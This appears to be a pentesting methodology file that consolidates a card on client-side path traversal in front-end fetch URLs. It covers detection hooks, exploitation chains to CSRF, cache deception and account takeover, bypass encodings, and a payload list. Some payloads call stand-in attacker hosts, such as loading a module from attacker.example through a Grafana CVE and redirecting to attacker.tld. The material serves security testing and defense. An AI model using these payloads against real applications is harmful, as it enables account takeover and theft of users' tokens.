---
name: client-side-path-traversal
description: Client-Side Path Traversal (CSPT / OSRF). Attacker-controlled path segments in a front-end fetch/XHR URL are traversed with ../ to reach a different same-origin API endpoint, turning a benign client request into CSRF, cache deception, or open redirect. Triggers: JavaScript building request URLs from location/params, ${id} path templates, SPA routers and client-side API clients. Use when front-end code concatenates untrusted input into an API path.
---

# client-side-path-traversal — consolidated hunting skill

> **Consolidated skill (card-built).** Folded from the methodology/cards/vuln library; card sources are cited inline. The cards directory under the engagement tree is left intact.

# ═══ Technique cards (folded from methodology/cards/vuln) ═══

_1 technique card folded into this skill:_

- `client-side-path-traversal.md`

## Cards

<!-- card:client-side-path-traversal.md -->
### ▸ Client-Side Path Traversal (CSPT / OSRF)
*source: `methodology/cards/vuln/client-side-path-traversal.md`*

# Client-Side Path Traversal (CSPT / OSRF)

`pentesting-web/client-side-path-traversal.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/client-side-path-traversal.md)

> Attacker-controlled data injected with ../ into a URL path built by front-end JS makes the victim's authenticated browser send same-origin requests to unintended endpoints, enabling CSRF/OSRF, cache deception, open-redirect/XSS chains and account takeover.

## Fire when you see (fingerprints)
- SPA code concatenating route params/slugs/IDs into fetch()/XHR paths (React Router, Next.js dynamic routes, Vue router params, Angular ActivatedRoute)
- Frontend API wrappers that prepend /api/ or /proxy/ and auto-attach auth headers/cookies
- UI gadgets (download/export buttons, image galleries) appending user-controlled fragments or file extensions to endpoints
- history.pushState / router.navigate helpers reconstructing URLs at hydration
- CMS/feature-flag content generating <link>/<style>/@import URLs
- Request builders like "/api/v2/teams/"+teamId+"/invites/"+inviteId
- Grafana /public/plugins/<plugin-id>/... paths


## Detection
- Use DevTools Initiator stack to trace an unexpected request back to its URL builder
- Diff the URL string immediately before dispatch against the path/query shown in the Network panel
- Hook window.fetch / XMLHttpRequest.prototype.open / history.pushState and log inputs matching /\.\.\//, flag init.credentials==='include'
- Watch for /api/%252e%252e/ double-decoded patterns, often inside base64 JSON bodies referencing route state
- Eval Villain extension to watch attacker-controlled sources reaching JS sinks; CSPT Burp Extension to cluster source->sink and reissue canary PoCs
- Edit routing hints in IndexedDB/localStorage with traversal payloads and reload (reinjected pre-hydration)


## Exploitation
- Inject ../ into a path param to retarget an authenticated request to a sibling endpoint on same origin (cookies/auth headers ride along)
- CSPT->CSRF/OSRF: escape intended resource path to re-enter sensitive POST/PUT/DELETE (password reset, payment approval, access revocation)
- Delimiter smuggling across two URL parses: encode ? and & (%3F/%26) so URLSearchParams returns them inside one param, second parse promotes them to query delimiters — e.g. teamId=../../../api/v2/user%3Femail=attacker%40example.com%26x=x + inviteId=../ yields effective PUT /api/v2/user?email=attacker@example.com
- CSPT->cache deception: retarget auth fetch to a static-looking suffix variant (../../v1/token.css) the CDN caches under a public key, then read back anonymously
- CSPT->open redirect->XSS/SSRF: traversal lands on an open-redirect endpoint bouncing to attacker JS/SSRF
- Grafana CVE-2025-4123: /public/plugins/../../../../..//attacker.example/poc/module.js loads attacker plugin module -> XSS (or full-read SSRF with Image Renderer installed)


## Escalation
- CSPT delimiter-smuggling changes primary email -> password-reset link to attacker -> account takeover
- ATO chain then defeats 2FA via a separate read-side JS prototype-chain lookup bypass
- Cache-deception variant: cached auth response (token) retrieved anonymously -> ATO
- XSS via plugin-module load -> session hijack / full account takeover (Grafana)


## Bypasses
- URL constructor is NOT a defense — it deliberately resolves dot segments
- Dot-segment variants: ..;/ , %2e%2e/ , %2e./%2e/ , double-encoded %252e%252e/ , UTF-8 homoglyphs
- Static-suffix tricks to flip CDN caching: .css .json .js .jpg ; matrix params
- _method=POST override combined with traversal to re-target destructive verbs


## Payloads
```
?doc=../../v1/admin/users
?file=../../v1/token.css
?next=..%2f..%2f..%2flogin/callback/%3FreturnUrl=https://attacker.tld/x
?action=../../payments/approve/.json&_method=POST
teamId=../../../api/v2/user%3Femail=attacker%40example.com%26x=x (inviteId=../)
/public/plugins/../../../../..//attacker.example/poc/module.js
```


## Tools
- CSPT Burp Extension (Doyensec)
- Eval Villain browser extension
- CSPT Playground (docker compose up)
- Chrome DevTools Initiator stack / Network panel
- custom fetch/XHR/pushState hooks


## Notes
- CSPT is same-origin client-side only — the traversal lands in the browser's own request builder, not the server filesystem
- Defense: validate each identifier against expected grammar, reject path/query delimiters before concatenation, allowlist final method + normalized pathname
- Grafana CVE-2025-4123 works without Editor perms and with anonymous access enabled; fixed in 10.4.18+security-01 / 11.x+security-01 lines / 12.0.0+security-01


## Related
- csrf-cross-site-request-forgery.md
- cache-deception/README.md
- open-redirect.md
- account-takeover.md
- 2fa-bypass.md
- deserialization/nodejs-proto-prototype-pollution (read-side prototype-chain lookup bypass)

---

